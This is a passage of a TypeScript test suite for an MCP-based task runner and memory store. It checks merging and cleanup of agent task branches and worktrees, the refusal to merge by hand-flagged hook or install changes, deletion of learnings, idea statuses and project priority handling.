  assert.equal(readFileSync(join(c.repo, 'feature.txt'), 'utf8'), 'main\n');
  assert.equal(taskRow('m-conflict').status, 'review');
  assert.ok(existsSync(c.wt), 'no cleanup after failure');
  assert.ok(dbmod.db.prepare("SELECT 1 FROM log WHERE ref = 'm-conflict' AND text LIKE 'Merge m-conflict failed%'").get());

  // Hook failure: hooks run (the user approved), a failing pre-commit stops the commit.
  const h = mergeRepo('m-hook');
  writeFileSync(join(h.repo, '.git/hooks/pre-commit'), '#!/bin/sh\necho "lint failed" >&2\nexit 1\n', { mode: 0o755 });
  const hh = h.g('rev-parse', 'HEAD');
  assert.throws(() => merge.mergeTask('m-hook'), /git commit failed[\s\S]*lint failed/);
  assert.equal(h.g('rev-parse', 'HEAD'), hh);
  assert.equal(h.g('status', '--porcelain'), 'M export/memory.json');
  assert.equal(h.g('diff', '--cached', '--name-only'), '', 'index empty again');
  assert.ok(!existsSync(join(h.repo, '.git/SQUASH_MSG')));
  assert.equal(taskRow('m-hook').status, 'review');
});

test('merge: refuses on staged index, wrong branch, hook/install hints, running task and wrong status', async () => {
  const merge = await import('../runner/merge.ts');
  const { g } = mergeRepo('m-refuse');
  const head = g('rev-parse', 'HEAD');
  g('add', 'export/memory.json');
  assert.throws(() => merge.mergeTask('m-refuse'), /Index of the main repo is not empty/);
  g('reset', '-q');
  g('checkout', '-q', '-b', 'other');
  assert.throws(() => merge.mergeTask('m-refuse'), /Main repo is on other, not on base branch main/);
  g('checkout', '-q', 'main');
  const setResult = (r: string) => dbmod.db.prepare("UPDATE tasks SET result = ? WHERE id = 'm-refuse'").run(r);
  setResult(`${lib.HOOK_WARNING}: .husky/pre-commit\n\nReport`);
  assert.throws(() => merge.mergeTask('m-refuse'), /hook\/script configuration - please merge by hand/);
  setResult(`Report\n\n${lib.INSTALL_SKIPPED_NOTE}: package.json`);
  assert.throws(() => merge.mergeTask('m-refuse'), /Install was skipped.*merge by hand/);
  setResult('Report');
  mkdirSync(join(HOME_DIR, 'runner'), { recursive: true });
  writeFileSync(lib.LOCK, JSON.stringify({ pid: 1, task: 'm-refuse', started: '' }));
  try { assert.throws(() => merge.mergeTask('m-refuse'), /runner is working on m-refuse/); }
  finally { execFileSync('rm', ['-f', lib.LOCK]); }
  dbmod.db.prepare("UPDATE tasks SET status = 'open' WHERE id = 'm-refuse'").run();
  assert.throws(() => merge.mergeTask('m-refuse'), /only works for code tasks in status review/);
  assert.equal(g('rev-parse', 'HEAD'), head, 'nothing merged');
  assert.equal(g('status', '--porcelain'), 'M export/memory.json');
});

test('save_task merge: true over MCP: validation, success message', async () => {
  const { g } = mergeRepo('m-mcp');
  const r = await mcp([
    ['save_task', { merge: true }],
    ['save_task', { id: 'm-mcp', merge: true, status: 'done' }],
    ['save_task', { id: 'no-such-task', merge: true }],
    ['save_task', { id: 'm-mcp', merge: true }],
    ['get', { id: 'm-mcp' }],
  ]);
  assert.match(r[0], /merge needs id.*\[ERR\]/);
  assert.match(r[1], /merge only with id, no other fields \(status\).*\[ERR\]/);
  assert.match(r[2], /Unknown task.*\[ERR\]/);
  assert.match(r[3], /^Merged: m-mcp as [0-9a-f]+ \(claude\/m-mcp -> main\): feat: add feature\nCleanup m-mcp: worktree removed, branch claude\/m-mcp deleted$/);
  assert.match(r[4], /status: done/);
  assert.equal(g('log', '-1', '--format=%s'), 'feat: add feature');
  assert.ok(!existsSync(lib.worktreeOf('m-mcp')));
});

test('cleanup: done/discarded tasks lose clean worktrees, dirty ones are kept and logged once', async () => {
  const merge = await import('../runner/merge.ts');
  const { db } = dbmod;
  const setStatus = (id: string, s: string) => db.prepare('UPDATE tasks SET status = ? WHERE id = ?').run(s, id);
  db.exec("DELETE FROM tasks WHERE status IN ('done', 'discarded')");
  const done = mergeRepo('c-done'); setStatus('c-done', 'done');           // done by hand: branch stays
  const gone = mergeRepo('c-gone'); setStatus('c-gone', 'discarded');      // discarded: branch renamed
  gone.g('branch', 'claude/discarded/c-gone', 'main');                     // already taken: suffix instead of overwrite
  const dirty = mergeRepo('c-dirty'); setStatus('c-dirty', 'discarded');
  writeFileSync(join(dirty.wt, 'wip.txt'), 'x');
  const review = mergeRepo('c-review');                                    // still in review: untouched
  const has = (repo: string, b: string) => !!lib.tryGit(repo, 'rev-parse', '--verify', '--quiet', 'refs/heads/' + b);

  const out = merge.cleanupAll(db);
  assert.ok(!existsSync(done.wt)); assert.ok(has(done.repo, 'claude/c-done'), 'branch kept without merge');
  assert.ok(!existsSync(gone.wt)); assert.ok(!has(gone.repo, 'claude/c-gone'));
  const renamed = gone.g('branch', '--list', 'claude/discarded/*').split('\n').map(s => s.trim()).sort();
  assert.equal(renamed.length, 2); assert.match(renamed[1], /^claude\/discarded\/c-gone-[0-9a-f]+$/);
  assert.ok(existsSync(join(dirty.wt, 'wip.txt')), 'dirty worktree kept');
  assert.ok(has(dirty.repo, 'claude/c-dirty'), 'dirty branch kept');
  assert.ok(existsSync(review.wt), 'review task untouched');
  assert.equal(out.length, 3, out.join('\n'));
  assert.match(out.join('\n'), /Cleanup c-dirty: worktree .* has uncommitted changes, nothing removed/);
  assert.equal(done.g('worktree', 'list', '--porcelain').split('\n').filter(l => l.startsWith('worktree ')).length, 1, 'pruned');

  // Second tick: nothing left to do, the dirty worktree is not logged again.
  assert.deepEqual(merge.cleanupAll(db), []);
  assert.equal(db.prepare("SELECT count(*) c FROM log WHERE ref = 'c-dirty' AND text LIKE '%uncommitted%'").get()!.c, 1);
});

// ---------- v1.5: delete learnings, idea status in_progress, clearing prio ----------
test('save_learning delete: removes row and links, logs without text, unknown id fails', async () => {
  const r = await mcp([
    ['save_learning', { id: 'learn-del', text: 'secret learning text', kind: 'tech' }],
    ['save_project', { id: 'p-del', name: 'Project Del' }],
    ['link', { from: 'learn-del', to: 'p-del', kind: 'part_of' }],
    ['save_learning', { id: 'learn-del', delete: true, text: 'x' }],
    ['save_learning', { delete: true }],
    ['save_learning', { id: 'learn-del', delete: true }],
    ['save_learning', { id: 'learn-missing', delete: true }],
    ['get', { id: 'learn-del' }],
  ]);
  assert.match(r[3], /only with id, no other fields \(text\).*\[ERR\]/);
  assert.match(r[4], /needs id.*\[ERR\]/);
  assert.equal(r[5], 'Deleted: learn-del');
  assert.match(r[6], /Unknown learning.*\[ERR\]/);
  assert.match(r[7], /Unknown id.*\[ERR\]/);
  const { db } = dbmod;
  assert.equal(db.prepare("SELECT count(*) c FROM learnings WHERE id = 'learn-del'").get()!.c, 0);
  assert.equal(db.prepare("SELECT count(*) c FROM links WHERE a = 'learn-del' OR b = 'learn-del'").get()!.c, 0);
  const logs = db.prepare("SELECT text FROM log WHERE ref = 'learn-del'").all().map(l => l.text);
  assert.deepEqual(logs, ['Learning learn-del deleted (app)']);
  assert.equal(db.prepare("SELECT count(*) c FROM log WHERE text LIKE '%secret%'").get()!.c, 0);
  const exp = readFileSync(join(HOME_DIR, 'export', 'memory.json'), 'utf8');
  assert.doesNotMatch(exp, /secret learning text/);
  assert.match(exp, /Learning learn-del deleted \(app\)/);
  assert.equal(db.prepare('PRAGMA secure_delete').get()!.secure_delete, 1);
});

test('idea status in_progress counts as open in save_idea, list_ideas and overview', async () => {
  const r = await mcp([
    ['save_idea', { id: 'idea-run', title: 'Being built', status: 'in_progress' }],
    ['save_idea', { id: 'idea-done', title: 'Finished idea', status: 'implemented' }],
    ['save_idea', { id: 'idea-bad', title: 'Wrong', status: 'umgesetzt' }],
    ['list_ideas', {}],
    ['list_ideas', { status: 'in_progress' }],
    ['overview', {}],
    ['save_idea', { title: 'Without id' }],
  ]);
  assert.equal(r[0], 'Created: idea-run');
  assert.match(r[2], /status must be one of.*\[ERR\]/);
  assert.match(r[3], /idea-run \| in_progress/); assert.doesNotMatch(r[3], /idea-done/);
  assert.match(r[4], /idea-run/);
  assert.match(r[5], /IDEAS open \(\d+\):.*idea-run Being built \[in_progress\]/);
  assert.doesNotMatch(r[5], /idea-done/);
  assert.match(r[6], /^Created: idea-\d+$/);
});

test('save_project prio 0 or null clears the priority, other values fail', async () => {
  const prio = () => dbmod.db.prepare("SELECT prio FROM projects WHERE id = 'p-prio'").get()!.prio;
  let r = await mcp([['save_project', { id: 'p-prio', name: 'Prio', prio: 2 }], ['save_project', { id: 'p-prio', prio: 0 }]]);
  assert.equal(r[1], 'Updated: p-prio'); assert.equal(prio(), null);
  r = await mcp([['save_project', { id: 'p-prio', prio: 5 }], ['save_project', { id: 'p-prio', prio: null }],
    ['save_project', { id: 'p-prio', prio: 6 }], ['save_project', { id: 'p-prio', prio: -1 }], ['save_project', { id: 'p-prio', prio: 1.5 }]]);
  assert.equal(prio(), null);
  for (const x of r.slice(2)) assert.match(x, /prio must.*\[ERR\]/);
});
